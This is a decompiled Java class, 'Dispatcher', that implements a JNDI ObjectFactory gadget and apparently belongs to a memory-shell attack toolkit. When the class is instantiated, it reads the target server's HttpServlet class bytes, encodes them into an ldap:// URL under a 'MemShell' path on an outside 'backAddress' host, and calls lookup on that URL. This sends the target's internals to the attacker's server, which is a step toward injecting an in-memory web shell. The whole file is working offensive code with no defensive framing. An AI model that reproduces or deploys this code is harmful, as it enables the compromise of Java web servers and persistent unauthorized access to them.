/*
 * Decompiled with CFR 0.153-SNAPSHOT (d6f6758-dirty).
 */
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.util.Base64;
import java.util.HashMap;
import java.util.Hashtable;
import java.util.Map;
import javax.naming.Context;
import javax.naming.InitialContext;
import javax.naming.Name;
import javax.naming.spi.ObjectFactory;

public class Dispatcher
implements ObjectFactory {
    private static String backAddress;

    public Dispatcher() {
        try {
            Map<String, Object> classObj = this.getTargetClass();
            String className = classObj.get("className").toString();
            byte[] classBody = (byte[])classObj.get("classBody");
            InitialContext context = new InitialContext();
            String classBodyStr = Dispatcher.base64encode(classBody);
            classBodyStr = classBodyStr.replace("/", "_").replace("+", "|");
            String ldap = String.format("ldap://%s/%s/%s", backAddress, "MemShell", Base64.getEncoder().encodeToString(className.getBytes()));
            int blockSize = classBodyStr.length() / 120;
            boolean dynamic = false;
            for (int i = 0; i < blockSize; ++i) {
                ldap = ldap + "/" + classBodyStr.substring(i * 120, i * 120 + 120);
            }
            int remaining = classBodyStr.length() % 120;
            ldap = ldap + "/" + classBodyStr.substring(blockSize * 120, blockSize * 120 + remaining);
            context.lookup(ldap);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    private Map<String, Object> getTargetClass() throws Exception {
        String[] targetClassArr;
        for (String targetClass : targetClassArr = new String[]{"/jakarta/servlet/http/HttpServlet.class", "/javax/servlet/http/HttpServlet.class"}) {
            InputStream input = this.getClass().getResourceAsStream(targetClass);
            if (input == null) continue;
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            byte[] buf = new byte[1024];
            int length = input.read(buf);
            while (length > 0) {
                bos.write(buf, 0, length);
                length = input.read(buf);
            }
            HashMap<String, Object> classObj = new HashMap<String, Object>();
            classObj.put("className", targetClass);
            classObj.put("classBody", bos.toByteArray());
            return classObj;
        }
        throw new Exception("can not find target class");
    }

    private static String base64encode(byte[] content) throws Exception {
        String result = "";
        String version2 = System.getProperty("java.version");
        if (version2.compareTo("1.9") >= 0) {
            Class<?> Base642 = Class.forName("java.util.Base64");
            Object Encoder2 = Base642.getMethod("getEncoder", null).invoke(Base642, null);
            result = (String)Encoder2.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder2, new Object[]{content});
        } else {
            Class<?> Base643 = Class.forName("sun.misc.BASE64Encoder");
            Object Encoder3 = Base643.newInstance();
            result = (String)Encoder3.getClass().getMethod("encode", byte[].class).invoke(Encoder3, new Object[]{content});
            result = result.replace("\n", "").replace("\r", "");
        }
        return result;
    }

    @Override
    public Object getObjectInstance(Object obj, Name name, Context nameCtx, Hashtable<?, ?> environment) throws Exception {
        return null;
    }
}

